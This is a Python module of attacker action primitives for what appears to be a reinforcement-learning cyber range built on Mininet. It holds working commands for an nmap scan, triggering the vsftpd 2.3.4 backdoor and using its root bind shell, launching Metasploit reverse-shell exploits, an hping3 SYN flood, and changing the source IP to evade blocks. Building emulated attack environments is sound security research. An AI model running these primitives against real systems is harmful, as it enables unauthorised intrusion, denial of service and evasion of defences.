#!/usr/bin/env python3
"""Real attacker action primitives, executed inside a Mininet host namespace via
``host.cmd(...)``. Each maps one README attacker action to a concrete command.
These are the real-track counterparts of the abstract-sim transitions; the RL
action ids are identical, only the outcome source differs (real tools + probes
here vs. probabilistic draws in sim_backend).

Exploit ground truth comes from one of two clean signals:
  * vsftpd 2.3.4 backdoor  -> a bind shell appears on TCP 6200 (msf-free, the
                              plan's default target; success = we can run a
                              command through it).
  * Metasploit reverse shell -> a callback lands on the CallbackListener
                              (success = listener.compromised(target_ip)).
"""
from __future__ import annotations

import re
import time

NMAP_PORTS = "1-1024,3306,4444,6200,8080"


# --------------------------------------------------------------------------- #
# Recon
# --------------------------------------------------------------------------- #
def scan(host, target_ip, ports=NMAP_PORTS, timeout=30):
    """nmap SYN scan. Returns {'open_ports': [int], 'raw': str}."""
    out = host.cmd(f"nmap -sS -Pn -p {ports} --host-timeout {timeout}s {target_ip}")
    open_ports = [int(m.group(1)) for m in re.finditer(r"^(\d+)/tcp\s+open", out, re.M)]
    return {"open_ports": open_ports, "raw": out}


# --------------------------------------------------------------------------- #
# Exploit
# --------------------------------------------------------------------------- #
def exploit_vsftpd_backdoor(host, target_ip, ftp_port=21, shell_port=6200, wait=3.0):
    """Trigger the vsftpd 2.3.4 backdoor and prove code execution.

    Sending a username ending in ':)' opens a root bind shell on 6200. We then
    connect and run `id`; success = we get shell output back.
    """
    trigger = (
        f"(printf 'USER evil:)\\r\\nPASS x\\r\\n'; sleep 1) | "
        f"nc -w 3 {target_ip} {ftp_port} >/dev/null 2>&1"
    )
    host.cmd(trigger)
    time.sleep(wait)
    out = host.cmd(f"echo id | nc -w 3 {target_ip} {shell_port} 2>/dev/null")
    success = ("uid=" in out)
    return {"success": success, "proof": out.strip()[:200]}


def exploit_metasploit(msf, target_ip, target_port, listener, module,
                       payload="cmd/unix/reverse", wait=6.0, extra=None):
    """Run a Metasploit module through msfrpc and judge success by the reverse
    callback. ``msf`` is a MetasploitSession (see mininet_env/msf.py). Returns
    {'success': bool, 'job': ...}."""
    t0 = time.time()
    opts = {"RHOSTS": target_ip, "RPORT": target_port,
            "LHOST": listener.host if listener.host != "0.0.0.0" else _guess_lhost(),
            "LPORT": listener.port}
    if extra:
        opts.update(extra)
    job = msf.run_exploit(module, payload, opts)
    time.sleep(wait)
    return {"success": listener.any_since(t0) != [], "job": job}


def _guess_lhost():
    import socket
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("10.0.0.1", 9)); ip = s.getsockname()[0]; s.close()
        return ip
    except OSError:
        return "10.0.9.1"


def cancel_exploit(host, pid=None):
    """Bail out of an in-flight exploit (README: pkill or os.kill a tracked PID)."""
    if pid:
        host.cmd(f"kill -INT {pid} 2>/dev/null")
    else:
        host.cmd("pkill -INT -f 'nc -w' 2>/dev/null; pkill -f msfconsole 2>/dev/null")


# --------------------------------------------------------------------------- #
# Disruption
# --------------------------------------------------------------------------- #
def flood_attempt(host, target_ip, port=80, duration=3.0):
    """hping3 SYN flood for `duration` seconds. Returns the background pid."""
    out = host.cmd(
        f"timeout {duration} hping3 -S --flood -p {port} {target_ip} "
        f">/tmp/flood_{host.name}.log 2>&1 & echo $!")
    return {"pid": out.strip().splitlines()[-1] if out.strip() else None}


# --------------------------------------------------------------------------- #
# Evasion
# --------------------------------------------------------------------------- #
def change_ip(host, new_ip, intf=None, prefix=16):
    """Change the attacker's source IP to evade a rate-limit-ip / block rule."""
    intf = intf or host.defaultIntf().name
    host.cmd(f"ip addr flush dev {intf}")
    host.cmd(f"ip addr add {new_ip}/{prefix} dev {intf}")
    host.cmd(f"ip link set {intf} up")
    host.setIP(new_ip, prefixLen=prefix, intf=intf)
    return {"ip": new_ip, "intf": intf}
